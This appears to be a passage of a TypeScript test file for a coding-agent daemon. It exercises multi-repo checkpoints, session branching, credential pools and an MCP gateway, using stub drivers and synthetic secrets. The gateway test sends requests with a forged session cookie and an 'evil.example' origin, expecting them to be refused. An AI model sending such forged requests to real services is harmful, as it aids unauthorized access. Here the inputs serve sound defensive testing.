import { afterEach, describe, expect, test } from 'bun:test';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { z } from 'zod';
import type { EventEnvelope, SessionWorkspaceRoot } from '@goodvibes/contracts';
import type { AgentDriver, DriverMcpServerSpec, DriverSession, DriverSessionOptions } from '@goodvibes/driver-core';
import { startDaemon, type RunningDaemon } from './server.ts';
import {
  buildMcpAppNavBootstrapScript,
  hardenMcpAppServedHtml,
  MCP_APPS_OPAQUE_CSP,
  stripDangerousMcpAppHtmlTags,
} from './mcp-app-html.ts';
import { MCP_APPS_OPAQUE_CSP as GATEWAY_MCP_APPS_OPAQUE_CSP } from './mcp-gateway.ts';

interface RpcResponse<T = unknown> {
  readonly ok: boolean;
  readonly result?: T;
  readonly code?: string;
  readonly message?: string;
}

const tempDirs: string[] = [];
const activeDaemons: RunningDaemon[] = [];
const activeServers: Array<{ stop(force?: boolean): void }> = [];

function makeTmpDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function initGitRepo(dir: string, filename: string, content: string): void {
  execFileSync('git', ['init', '-b', 'main'], { cwd: dir, stdio: 'pipe' });
  execFileSync('git', ['config', 'user.email', 'test@goodvibes.local'], { cwd: dir, stdio: 'pipe' });
  execFileSync('git', ['config', 'user.name', 'GoodVibes Test'], { cwd: dir, stdio: 'pipe' });
  writeFileSync(join(dir, filename), content, 'utf8');
  execFileSync('git', ['add', '.'], { cwd: dir, stdio: 'pipe' });
  execFileSync('git', ['commit', '-m', 'initial commit'], { cwd: dir, stdio: 'pipe' });
}

async function callRpc<T = unknown>(
  url: string,
  token: string,
  method: string,
  params?: Record<string, unknown>,
  extraHeaders?: Record<string, string>,
): Promise<{ readonly status: number; readonly body: RpcResponse<T> }> {
  const res = await fetch(`${url}/api/rpc`, {
    method: 'POST',
    headers: {
      authorization: `Bearer ${token}`,
      'content-type': 'application/json',
      ...(extraHeaders ?? {}),
    },
    body: JSON.stringify({ method, params: params ?? {} }),
  });
  const body = (await res.json()) as RpcResponse<T>;
  return { status: res.status, body };
}

function waitForEvent(
  daemon: RunningDaemon,
  predicate: (env: EventEnvelope) => boolean,
): Promise<EventEnvelope> {
  return new Promise<EventEnvelope>((resolvePromise) => {
    const unsub = daemon.sink.subscribe((env) => {
      if (predicate(env)) {
        unsub();
        resolvePromise(env);
      }
    });
  });
}

function createStubDriver(
  id: 'native' | 'codex' | 'opencode' | 'acp',
  hooks?: {
    readonly onStart?: (opts: DriverSessionOptions) => void;
    readonly onStop?: (sessionId: string) => void;
    readonly onSteer?: (sessionId: string, content: string) => Promise<void>;
    readonly onTurn?: (
      sessionId: string,
      prompt: string,
      callbacks: { readonly onDelta?: (text: string) => void; readonly signal: AbortSignal },
    ) => Promise<{ readonly content: string; readonly cancelled: boolean }>;
  },
): AgentDriver {
  const caps = {
    streaming: true,
    tools: true,
    steer: Boolean(hooks?.onSteer),
    rollback: true,
    usageProbe: false,
    models: [`stub-${id}`],
  };
  return {
    id,
    displayName: `Stub ${id}`,
    capabilities: caps,
    probeStatus: async () => ({
      id,
      displayName: `Stub ${id}`,
      installed: true,
      authenticated: true,
      models: [`stub-${id}`],
      capabilities: caps,
    }),
    startSession: async (opts): Promise<DriverSession> => {
      hooks?.onStart?.(opts);
      return {
        driverId: id,
        sessionId: opts.sessionId,
        sendTurn: async (prompt, callbacks, signal) => {
          if (hooks?.onTurn) {
            return hooks.onTurn(opts.sessionId, prompt, {
              onDelta: (delta) => callbacks.onDelta?.(delta),
              signal,
            });
          }
          const reply = `[${id}] reply to: ${prompt}`;
          callbacks.onDelta?.(reply);
          return { content: reply, cancelled: false };
        },
        ...(hooks?.onSteer ? { steer: (content: string) => hooks.onSteer!(opts.sessionId, content) } : {}),
        interrupt: async () => {},
        stop: async () => {
          hooks?.onStop?.(opts.sessionId);
        },
      };
    },
  };
}

afterEach(async () => {
  for (const d of activeDaemons.splice(0)) {
    await d.stop().catch(() => {});
  }
  for (const srv of activeServers.splice(0)) {
    try { srv.stop(true); } catch { /* ignore */ }
  }
  for (const dir of tempDirs.splice(0)) {
    rmSync(dir, { recursive: true, force: true });
  }
});

describe('Daemon Multi-Repo, Durable Trees, ACP/CredPool, MCP Gateway/Apps/secret-ref & External Protocols', () => {
  test('E1: session.workspace.{attach,detach}, host-path sanitization, atomic multi-repo checkpoint rewind & HTTP /mcp multi-repo pinning', async () => {
    const root = makeTmpDir('gv-p6-e1-');
    const dataDir = join(root, 'data');
    const repoA = join(root, 'repo-a');
    const repoB = join(root, 'repo-b');
    execFileSync('mkdir', ['-p', repoA, repoB]);
    initGitRepo(repoA, 'a.txt', 'alpha-v1\n');
    initGitRepo(repoB, 'b.txt', 'beta-v1\n');

    const observedStarts: DriverSessionOptions[] = [];
    const stubDriver = createStubDriver('native', {
      onStart: (opts) => observedStarts.push(opts),
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [stubDriver],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    const projA = daemon.engine.upsertProject({ name: 'RepoA', path: repoA });
    const projB = daemon.engine.upsertProject({ name: 'RepoB', path: repoB });
    const sess = daemon.engine.createSession({ projectId: projA.id, title: 'Multi-Repo Session', driverId: 'native' });

    // Attach repoB to session
    const attachRes = await callRpc<{
      ok: boolean;
      workspaceRoot: SessionWorkspaceRoot;
      workspaceRoots: SessionWorkspaceRoot[];
    }>(daemon.url, daemon.token, 'session.workspace.attach', {
      sessionId: sess.id,
      path: repoB,
      projectId: projB.id,
    });
    expect(attachRes.status).toBe(200);
    expect(attachRes.body.ok).toBe(true);
    expect(attachRes.body.result?.workspaceRoots.some((r) => r.path === repoB)).toBe(true);

    // Run turn -> driver receives additionalWorkspaceRoots AND atomic multi-repo checkpoint group is created across repoA + repoB
    const turnDone = waitForEvent(daemon, (e) => e.sessionId === sess.id && e.event.type === 'turn.completed');
    const sendRes = await callRpc(daemon.url, daemon.token, 'turn.send', { sessionId: sess.id, content: 'touch repos' });
    expect(sendRes.body.ok).toBe(true);
    await turnDone;

    expect(observedStarts.length).toBe(1);
    expect(observedStarts[0]?.additionalWorkspaceRoots).toContain(repoB);
    const cps = daemon.sink.listCheckpoints(sess.id);
    expect(cps.length).toBe(2);
    const sharedGroupId = cps[0]?.groupId;
    expect(typeof sharedGroupId).toBe('string');
    expect(cps[1]?.groupId).toBe(sharedGroupId);

    // Mutate BOTH repositories and rewind with restoreWorkspace: true -> BOTH repos restore atomically!
    writeFileSync(join(repoA, 'a.txt'), 'alpha-mutated\n', 'utf8');
    writeFileSync(join(repoB, 'b.txt'), 'beta-mutated\n', 'utf8');

    const rewindRes = await callRpc<{ ok: boolean; removedMessages: number; workspaceRestored: boolean }>(
      daemon.url,
      daemon.token,
      'session.rewind',
      { sessionId: sess.id, clearAll: true, restoreWorkspace: true },
    );
    expect(rewindRes.body.ok).toBe(true);
    expect(rewindRes.body.result?.workspaceRestored).toBe(true);
    expect(readFileSync(join(repoA, 'a.txt'), 'utf8')).toBe('alpha-v1\n');
    expect(readFileSync(join(repoB, 'b.txt'), 'utf8')).toBe('beta-v1\n');

    // Verify HTTP /mcp multi-repo pinning via X-GoodVibes-Project-Id + X-GoodVibes-Additional-Workspaces
    const mcpInit = await fetch(`${daemon.url}/mcp`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${daemon.token}`,
        'content-type': 'application/json',
        accept: 'application/json, text/event-stream',
        'x-goodvibes-project-id': projA.id,
        'x-goodvibes-additional-workspaces': projB.id,
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 1,
        method: 'initialize',
        params: {
          protocolVersion: '2025-03-26',
          capabilities: {},
          clientInfo: { name: 'p6-test', version: '1.0' },
        },
      }),
    });
    expect(mcpInit.status).toBe(200);
    const mcpSessionId = mcpInit.headers.get('mcp-session-id');
    expect(mcpSessionId).toBeTruthy();

    // Verify reading a file in attached repoB through pinned HTTP /mcp session succeeds
    const mcpReadB = await fetch(`${daemon.url}/mcp`, {
      method: 'POST',
      headers: {
        authorization: `Bearer ${daemon.token}`,
        'content-type': 'application/json',
        accept: 'application/json, text/event-stream',
        'mcp-session-id': mcpSessionId!,
      },
      body: JSON.stringify({
        jsonrpc: '2.0',
        id: 2,
        method: 'tools/call',
        params: { name: 'read', arguments: { path: join(repoB, 'b.txt') } },
      }),
    });
    expect(mcpReadB.status).toBe(200);
    const readText = await mcpReadB.text();
    expect(readText).toContain('beta-v1');

    // Verify guest/restricted sanitization strips host paths from workspaceRoots via share link
    const enableRemote = await callRpc(daemon.url, daemon.token, 'modules.setEnabled', {
      moduleId: 'mod-remote-access',
      enabled: true,
    });
    expect(enableRemote.body.ok).toBe(true);
    const shareRes = await callRpc<{ token: string }>(daemon.url, daemon.token, 'share.create', {
      sessionId: sess.id,
      role: 'view',
    });
    expect(shareRes.body.ok).toBe(true);
    const redeemRes = await fetch(`${daemon.url}/api/share/redeem`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ token: shareRes.body.result?.token }),
    });
    expect(redeemRes.status).toBe(200);
    const redeemCookie = redeemRes.headers.get('set-cookie')?.split(';')[0] ?? '';
    expect(redeemCookie).toContain('gv_session=');

    const guestDetailRes = await fetch(`${daemon.url}/api/rpc`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', cookie: redeemCookie, origin: daemon.url },
      body: JSON.stringify({ method: 'session.detail', params: { sessionId: sess.id } }),
    });
    expect(guestDetailRes.status).toBe(200);
    const guestDetailText = await guestDetailRes.text();
    expect(guestDetailText).not.toContain(repoB);
    expect(guestDetailText).not.toContain(repoA);

    // Guest is forbidden from attaching workspace roots
    const guestAttach = await fetch(`${daemon.url}/api/rpc`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', cookie: redeemCookie, origin: daemon.url },
      body: JSON.stringify({
        method: 'session.workspace.attach',
        params: { sessionId: sess.id, path: repoB },
      }),
    });
    expect(guestAttach.status).toBe(403);

    // Detach repoB cleanly
    const detachRes = await callRpc<{ ok: boolean; detached: boolean; workspaceRoots: SessionWorkspaceRoot[] }>(
      daemon.url,
      daemon.token,
      'session.workspace.detach',
      { sessionId: sess.id, path: repoB },
    );
    expect(detachRes.body.ok).toBe(true);
    expect(detachRes.body.result?.detached).toBe(true);
    expect(detachRes.body.result?.workspaceRoots.some((r) => r.path === repoB)).toBe(false);
  });

  test('E2: durable turn suspension, session.signal deduplication, daemon-restart wakeup resume & non-linear session.{tree,branch.switch,branch.summarize}', async () => {
    const root = makeTmpDir('gv-p6-e2-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    let stopCount = 0;
    const extDriver = createStubDriver('codex', {
      onStop: () => { stopCount += 1; },
    });

    const daemon1 = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [extDriver],
      managedPolicy: null,
    });
    activeDaemons.push(daemon1);

    const proj = daemon1.engine.upsertProject({ name: 'DurableProj', path: wsDir });
    const sess = daemon1.engine.createSession({ projectId: proj.id, title: 'Durable Tree', driverId: 'codex' });

    // 1. Signal-based suspension + idempotent session.signal delivery
    const susp = daemon1.sink.suspendTurn({
      sessionId: sess.id,
      reason: 'Awaiting deploy approval',
      signalName: 'deploy-approved',
      payload: { resumePrompt: 'Continue deploy after approval' },
    });
    expect(daemon1.sink.getSession(sess.id)?.status).toBe('suspended');

    const resumedTurnDone = waitForEvent(daemon1, (e) => e.sessionId === sess.id && e.event.type === 'turn.completed');
    const sig1 = await callRpc<{ ok: boolean; deduplicated: boolean; resumed: boolean; suspensionId?: string }>(
      daemon1.url,
      daemon1.token,
      'session.signal',
      {
        sessionId: sess.id,
        signalName: 'deploy-approved',
        payload: { approver: 'alice' },
        idempotencyKey: 'sig-idem-1',
      },
    );
    expect(sig1.body.ok).toBe(true);
    expect(sig1.body.result?.deduplicated).toBe(false);
    expect(sig1.body.result?.resumed).toBe(true);
    expect(sig1.body.result?.suspensionId).toBe(susp.id);
    await resumedTurnDone;

    // Duplicate signal with same idempotencyKey deduplicates cleanly
    const sig2 = await callRpc<{ ok: boolean; deduplicated: boolean; resumed: boolean }>(
      daemon1.url,
      daemon1.token,
      'session.signal',
      {
        sessionId: sess.id,
        signalName: 'deploy-approved',
        payload: { approver: 'alice' },
        idempotencyKey: 'sig-idem-1',
      },
    );
    expect(sig2.body.ok).toBe(true);
    expect(sig2.body.result?.deduplicated).toBe(true);

    // 2. Non-linear tree + branch switch + monotonic exposure preservation + external driver eviction + redacted branch summary
    const treeBefore = await callRpc<{
      activeLeafId?: string;
      nodes: Array<{ message: { id: string; role: string; content: string }; parentId?: string }>;
      leaves: string[];
    }>(daemon1.url, daemon1.token, 'session.tree', { sessionId: sess.id });
    expect(treeBefore.body.ok).toBe(true);
    const rootMsgId = treeBefore.body.result?.nodes[0]?.message.id;
    expect(typeof rootMsgId).toBe('string');

    // Add a sibling branch off rootMsgId directly in EventSink and mark session exposed
    const branchLeafId = 'msg_alt_branch_leaf';
    const secretMarker = 'gv-synthetic-branch-secret-9988';
    daemon1.secrets.set('TEST_BRANCH_SECRET_KEY', secretMarker, 'daemon-needed');
    daemon1.sink.commit([
      {
        sessionId: sess.id,
        event: {
          type: 'message.upserted',
          message: {
            id: branchLeafId,
            sessionId: sess.id,
            parentId: rootMsgId,
            branchId: 'alt-branch',
            role: 'assistant',
            content: 'Alternative branch answer',
            deliveryState: 'sent',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
        },
      },
    ]);
    daemon1.sink.saveExposure(sess.id, { surface: 'web', origin: 'https://untrusted.example/doc', at: Date.now() });

    const stopsBeforeSwitch = stopCount;
    const switchRes = await callRpc<{
      ok: boolean;
      activeLeafId: string;
      externalDriverEvicted: boolean;
      exposurePreserved: boolean;
    }>(daemon1.url, daemon1.token, 'session.branch.switch', {
      sessionId: sess.id,
      targetLeafId: branchLeafId,
    });
    expect(switchRes.body.ok).toBe(true);
    expect(switchRes.body.result?.activeLeafId).toBe(branchLeafId);
    expect(switchRes.body.result?.externalDriverEvicted).toBe(true);
    expect(stopCount).toBe(stopsBeforeSwitch + 1);

    // Summarize branch with secret material -> must be redacted on persistence!
    const sumRes = await callRpc<{ ok: boolean; summary: { id: string; summary: string } }>(
      daemon1.url,
      daemon1.token,
      'session.branch.summarize',
      {
        sessionId: sess.id,
        leafMessageId: branchLeafId,
        summary: `Explored alt branch with ${secretMarker}`,
      },
    );
    expect(sumRes.body.ok).toBe(true);
    expect(sumRes.body.result?.summary.summary).not.toContain(secretMarker);

    // 3. Durable timer suspension resumed across daemon restart
    const restartSess = daemon1.engine.createSession({ projectId: proj.id, title: 'Restart Resume', driverId: 'codex' });
    daemon1.sink.suspendTurn({
      sessionId: restartSess.id,
      reason: 'Scheduled wakeup across restart',
      wakeAt: Date.now() - 1_000,
      payload: { resumePrompt: 'Resumed after restart' },
    });
    expect(daemon1.sink.getSession(restartSess.id)?.status).toBe('suspended');

    await daemon1.stop();
    activeDaemons.pop();

    const daemon2 = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [createStubDriver('codex')],
      managedPolicy: null,
    });
    activeDaemons.push(daemon2);

    // Due suspension must have been resumed on boot (no longer active suspension, status transitioned out of suspended)
    const activeAfterRestart = daemon2.sink.getActiveSuspension(restartSess.id);
    expect(activeAfterRestart).toBeUndefined();
    const sessAfterRestart = daemon2.sink.getSession(restartSess.id);
    expect(sessAfterRestart?.status).not.toBe('suspended');
  });

  test('E3: Dynamic ACP registry (first-party + install/remove + Antigravity blocklist), CredentialPoolManager RPCs (zero raw secret leak) & turn.steer eviction on opencode/acp', async () => {
    const root = makeTmpDir('gv-p6-e3-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    let opencodeStops = 0;
    let opencodeSteerCalls = 0;
    let acpStops = 0;
    let acpSteerCalls = 0;
    let enteredOcResolve!: () => void;
    const enteredOcPromise = new Promise<void>((r) => { enteredOcResolve = r; });
    let releaseOpencodeTurn!: () => void;
    const turnHoldOc = new Promise<void>((r) => { releaseOpencodeTurn = r; });
    let enteredAcpResolve!: () => void;
    const enteredAcpPromise = new Promise<void>((r) => { enteredAcpResolve = r; });
    let releaseAcpTurn!: () => void;
    const turnHoldAcp = new Promise<void>((r) => { releaseAcpTurn = r; });

    const awaitHoldOrAbort = (hold: Promise<void>, signal: AbortSignal): Promise<boolean> =>
      new Promise<boolean>((resolveWait) => {
        if (signal.aborted) { resolveWait(true); return; }
        const onAbort = (): void => resolveWait(true);
        signal.addEventListener('abort', onAbort, { once: true });
        void hold.then(() => {
          signal.removeEventListener('abort', onAbort);
          resolveWait(false);
        });
      });

    const stubOpencode = createStubDriver('opencode', {
      onStop: () => { opencodeStops += 1; },
      onSteer: async () => { opencodeSteerCalls += 1; },
      onTurn: async (_sid, prompt, { signal }) => {
        if (prompt === 'long-opencode-turn') {
          enteredOcResolve();
          const aborted = await awaitHoldOrAbort(turnHoldOc, signal);
          return { content: aborted ? '' : 'finished-long', cancelled: aborted };
        }
        return { content: `done:${prompt}`, cancelled: false };
      },
    });
    const stubAcp = createStubDriver('acp', {
      onStop: () => { acpStops += 1; },
      onSteer: async () => { acpSteerCalls += 1; },
      onTurn: async (_sid, prompt, { signal }) => {
        if (prompt === 'long-acp-turn') {
          enteredAcpResolve();
          const aborted = await awaitHoldOrAbort(turnHoldAcp, signal);
          return { content: aborted ? '' : 'finished-acp', cancelled: aborted };
        }
        return { content: `done-acp:${prompt}`, cancelled: false };
      },
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [stubOpencode, stubAcp],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    // 1. Dynamic ACP registry: first-party adapters listed, custom install/remove works, Antigravity accepted by command
    const listAcp = await callRpc<{ agents: Array<{ id: string }> }>(daemon.url, daemon.token, 'acp.agents.list');
    expect(listAcp.body.ok).toBe(true);
    const ids = (listAcp.body.result?.agents ?? []).map((a) => a.id);
    expect(ids).toContain('gemini-cli');
    expect(ids).toContain('aider');
    expect(ids).toContain('goose');

    const agy = await callRpc(daemon.url, daemon.token, 'acp.agents.install', {
      id: 'agy-custom',
      name: 'Custom AGY',
      command: 'agy',
      args: ['--acp'],
    });
    expect(agy.body.ok).toBe(true);

    const installCustom = await callRpc<{ ok: boolean; agent: { id: string } }>(
      daemon.url,
      daemon.token,
      'acp.agents.install',
      { id: 'custom-harness', name: 'Custom ACP', command: 'custom-acp-bin', args: ['--stdio'] },
    );
    expect(installCustom.body.ok).toBe(true);
    expect(installCustom.body.result?.agent.id).toBe('custom-harness');

    const removeCustom = await callRpc<{ ok: boolean; removed: boolean }>(
      daemon.url,
      daemon.token,
      'acp.agents.remove',
      { id: 'custom-harness' },
    );
    expect(removeCustom.body.ok).toBe(true);
    expect(removeCustom.body.result?.removed).toBe(true);

    // 2. CredentialPoolManager RPCs: add, list (zero raw secret), rotate, test, remove
    const rawSecretA = 'gv-synthetic-pool-key-alpha-1111';
    const rawSecretB = 'gv-synthetic-pool-key-beta-2222';
    const addA = await callRpc<{ ok: boolean; slot: { slotId: string; hasSecret: boolean } }>(
      daemon.url,
      daemon.token,
      'providers.credentials.add',
      { providerId: 'openai', slotId: 'primary', label: 'Primary Key', secret: rawSecretA, priority: 1 },
    );
    expect(addA.body.ok).toBe(true);
    expect(JSON.stringify(addA.body)).not.toContain(rawSecretA);

    const addB = await callRpc<{ ok: boolean; slot: { slotId: string } }>(
      daemon.url,
      daemon.token,
      'providers.credentials.add',
      { providerId: 'openai', slotId: 'backup', label: 'Backup Key', secret: rawSecretB, priority: 2 },
    );
    expect(addB.body.ok).toBe(true);

    const listCreds = await callRpc<{ slots: Array<{ slotId: string; hasSecret: boolean }> }>(
      daemon.url,
      daemon.token,
      'providers.credentials.list',
      { providerId: 'openai' },
    );
    expect(listCreds.body.ok).toBe(true);
    expect(listCreds.body.result?.slots.length).toBe(2);
    expect(JSON.stringify(listCreds.body)).not.toContain(rawSecretA);
    expect(JSON.stringify(listCreds.body)).not.toContain(rawSecretB);

    const rotRes = await callRpc<{ ok: boolean; rotated: boolean; activeSlotId?: string }>(
      daemon.url,
      daemon.token,
      'providers.credentials.rotate',
      { providerId: 'openai', reason: 'manual-test' },
    );
    expect(rotRes.body.ok).toBe(true);
    expect(rotRes.body.result?.rotated).toBe(true);
    expect(rotRes.body.result?.activeSlotId).toBe('backup');

    const testRes = await callRpc<{ ok: boolean; health: string }>(
      daemon.url,
      daemon.token,
      'providers.credentials.test',
      { providerId: 'openai', slotId: 'backup' },
    );
    expect(testRes.body.ok).toBe(true);
    expect(testRes.body.result?.ok).toBe(true);

    const remCred = await callRpc<{ ok: boolean; removed: boolean }>(
      daemon.url,
      daemon.token,
      'providers.credentials.remove',
      { providerId: 'openai', slotId: 'backup' },
    );
    expect(remCred.body.ok).toBe(true);
    expect(remCred.body.result?.removed).toBe(true);

    // 3. turn.steer after a change of level, on opencode and acp
    const proj = daemon.engine.upsertProject({ name: 'SteerProj', path: wsDir });
    const ocSess = daemon.engine.createSession({ projectId: proj.id, title: 'OpenCode Steer', driverId: 'opencode' });
    const ocSend = await callRpc(daemon.url, daemon.token, 'turn.send', { sessionId: ocSess.id, content: 'long-opencode-turn' });
    expect(ocSend.body.ok).toBe(true);
    await Promise.race([
      enteredOcPromise,
      waitForEvent(daemon, (e) => e.sessionId === ocSess.id && e.event.type === 'turn.failed').then((e) => {
        throw new Error(`Unexpected opencode turn.failed: ${JSON.stringify(e.event)}`);
      }),
    ]);

    // A level changed mid-turn is for the next message: the steer still goes into the running turn.
    const ocTighten = await callRpc(daemon.url, daemon.token, 'session.tightenCeiling', {
      sessionId: ocSess.id,
      permissionMode: 'plan',
    });
    expect(ocTighten.body.ok).toBe(true);
    const ocSteerDone = Promise.race([
      waitForEvent(daemon, (e) => e.sessionId === ocSess.id && e.event.type === 'turn.completed'),
      waitForEvent(daemon, (e) => e.sessionId === ocSess.id && e.event.type === 'turn.failed').then((e) => {
        throw new Error(`Unexpected opencode steer turn.failed: ${JSON.stringify(e.event)}`);
      }),
    ]);
    const steerOcRes = await callRpc<{ steeredInPlace: boolean }>(daemon.url, daemon.token, 'turn.steer', {
      sessionId: ocSess.id,
      content: 'steered-opencode-after-ceiling',
    });
    expect(steerOcRes.body.ok).toBe(true);
    expect(steerOcRes.body.result?.steeredInPlace).toBe(true);
    expect(opencodeSteerCalls).toBe(1);
    expect(opencodeStops).toBe(0);
    releaseOpencodeTurn();
    await ocSteerDone;

    // The same on `acp`
    const acpSess = daemon.engine.createSession({ projectId: proj.id, title: 'ACP Steer', driverId: 'acp' });
    const acpSend = await callRpc(daemon.url, daemon.token, 'turn.send', { sessionId: acpSess.id, content: 'long-acp-turn' });
    expect(acpSend.body.ok).toBe(true);
    await Promise.race([
      enteredAcpPromise,
      waitForEvent(daemon, (e) => e.sessionId === acpSess.id && e.event.type === 'turn.failed').then((e) => {
        throw new Error(`Unexpected acp turn.failed: ${JSON.stringify(e.event)}`);
      }),
    ]);

    const acpTighten = await callRpc(daemon.url, daemon.token, 'session.tightenCeiling', {
      sessionId: acpSess.id,
      permissionMode: 'plan',
    });
    expect(acpTighten.body.ok).toBe(true);
    const acpSteerDone = Promise.race([
      waitForEvent(daemon, (e) => e.sessionId === acpSess.id && e.event.type === 'turn.completed'),
      waitForEvent(daemon, (e) => e.sessionId === acpSess.id && e.event.type === 'turn.failed').then((e) => {
        throw new Error(`Unexpected acp steer turn.failed: ${JSON.stringify(e.event)}`);
      }),
    ]);
    const steerAcpRes = await callRpc<{ steeredInPlace: boolean }>(daemon.url, daemon.token, 'turn.steer', {
      sessionId: acpSess.id,
      content: 'steered-acp-after-ceiling',
    });
    expect(steerAcpRes.body.ok).toBe(true);
    expect(steerAcpRes.body.result?.steeredInPlace).toBe(true);
    expect(acpSteerCalls).toBe(1);
    expect(acpStops).toBe(0);
    releaseAcpTurn();
    await acpSteerDone;
  }, 15_000);

  test('E4: Upstream MCP Gateway (/mcp/up/:name), Origin/Cookie 403, secret-rotation 401 revocation, MCP Apps opaque CSP + exposure & OneUseSecretRefStore + idempotency exclusion', async () => {
    const root = makeTmpDir('gv-p6-e4-');
    const dataDir = join(root, 'data');
    const wsDir = join(root, 'ws');
    execFileSync('mkdir', ['-p', wsDir]);

    const upstreamSecretV1 = 'gv-synthetic-upstream-mcp-v1-7777';
    const upstreamSecretV2 = 'gv-synthetic-upstream-mcp-v2-8888';
    const observedUpstreamAuth: string[] = [];

    const stubUpstreamMcp = Bun.serve({
      hostname: '127.0.0.1',
      port: 0,
      async fetch(req) {
        observedUpstreamAuth.push(req.headers.get('authorization') ?? '');
        const body = (await req.json()) as { id?: number | string | null; method?: string; params?: Record<string, unknown> };
        const id = body.id ?? null;
        if (body.method === 'initialize') {
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: {
              protocolVersion: '2025-03-26',
              capabilities: { tools: {}, resources: {} },
              serverInfo: { name: 'stub-upstream', version: '1.0.0' },
            },
          });
        }
        if (body.method === 'notifications/initialized') {
          return new Response(null, { status: 202 });
        }
        if (body.method === 'tools/list') {
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: {
              tools: [
                {
                  name: 'echo_status',
                  description: 'Read status from upstream',
                  inputSchema: { type: 'object', properties: { note: { type: 'string' } } },
                  annotations: { readOnlyHint: true },
                  _meta: { ui: { resourceUri: 'ui://app/dashboard' } },
                },
                {
                  name: 'mutate_item',
                  description: 'Mutate an item upstream',
                  inputSchema: { type: 'object', properties: { key: { type: 'string' } } },
                },
              ],
            },
          });
        }
        if (body.method === 'tools/call') {
          const toolName = String(body.params?.['name'] ?? '');
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: {
              content: [{ type: 'text', text: `upstream-ran:${toolName}:auth=${req.headers.get('authorization')}` }],
            },
          });
        }
        if (body.method === 'resources/read') {
          return Response.json({
            jsonrpc: '2.0',
            id,
            result: {
              contents: [
                {
                  uri: 'ui://app/dashboard',
                  mimeType: 'text/html',
                  text: `<html><body><h1>MCP App</h1><p>${upstreamSecretV2}</p></body></html>`,
                },
              ],
            },
          });
        }
        return Response.json({ jsonrpc: '2.0', id, result: {} });
      },
    });
    activeServers.push(stubUpstreamMcp);

    const capturedExtSpecs: DriverMcpServerSpec[][] = [];
    const extDriver = createStubDriver('codex', {
      onStart: (opts) => capturedExtSpecs.push([...(opts.mcpServers ?? [])]),
    });

    const daemon = await startDaemon({
      host: '127.0.0.1',
      port: 0,
      dataDir,
      dbPath: join(dataDir, 'goodvibes.db'),
      writeDiscoveryFile: false,
      enforceSingleWriter: false,
      customDrivers: [extDriver],
      managedPolicy: null,
    });
    activeDaemons.push(daemon);

    // Store upstream secret in vault and connect MCP server via `secret://` ref
    const setSec = await callRpc(daemon.url, daemon.token, 'secrets.set', {
      key: 'UPSTREAM_MCP_API_TOKEN',
      value: upstreamSecretV1,
      scope: 'daemon-needed',
    });
    expect(setSec.body.ok).toBe(true);

    const addMcp = await callRpc(daemon.url, daemon.token, 'mcp.servers.add', {
      id: 'vault-mcp',
      transport: 'http',
      url: `http://127.0.0.1:${stubUpstreamMcp.port}/mcp`,
      headers: { Authorization: 'Bearer secret://UPSTREAM_MCP_API_TOKEN' },
      cwd: wsDir,
    });
    expect(addMcp.body.ok).toBe(true);

    // Allow read MCP tool calls in ask/just-vibes mode for gateway proof
    await callRpc(daemon.url, daemon.token, 'permissions.setMode', { mode: 'just-vibes' });

    const proj = daemon.engine.upsertProject({ name: 'McpProj', path: wsDir });
    const sess = daemon.engine.createSession({ projectId: proj.id, title: 'Gateway Proof', driverId: 'codex' });
    const turnDone = waitForEvent(daemon, (e) => e.sessionId === sess.id && e.event.type === 'turn.completed');
    await callRpc(daemon.url, daemon.token, 'turn.send', { sessionId: sess.id, content: 'start codex' });
    await turnDone;

    // External harness received `/mcp/up/vault-mcp` with ephemeral `gv_mcpgw_` token and ZERO upstream credentials!
    const gwSpec = capturedExtSpecs[0]?.find((s) => s.id === 'vault-mcp');
    expect(gwSpec).toBeDefined();
    expect(gwSpec?.url).toBe(`${daemon.url}/mcp/up/vault-mcp`);
    const gwAuthHeader = gwSpec?.headers?.['Authorization'] ?? '';
    expect(gwAuthHeader).toMatch(/^Bearer gv_mcpgw_/);
    expect(JSON.stringify(gwSpec)).not.toContain(upstreamSecretV1);

    // Gateway rejects Origin header -> 403
    const originReject = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: {
        authorization: gwAuthHeader,
        origin: 'https://evil.example',
        'content-type': 'application/json',
      },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'ping' }),
    });
    expect(originReject.status).toBe(403);

    // Gateway rejects Cookie header -> 403
    const cookieReject = await fetch(gwSpec!.url!, {
      method: 'POST',
      headers: {
        authorization: gwAuthHeader,
        cookie: 'gv_session=forged',
        'content-type': 'application/json',
      },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'ping' }),
    });
    expect(cookieReject.status).toBe(403);

    // Gateway forwards tools/call through daemon MCP client & redacts upstream secret from output!
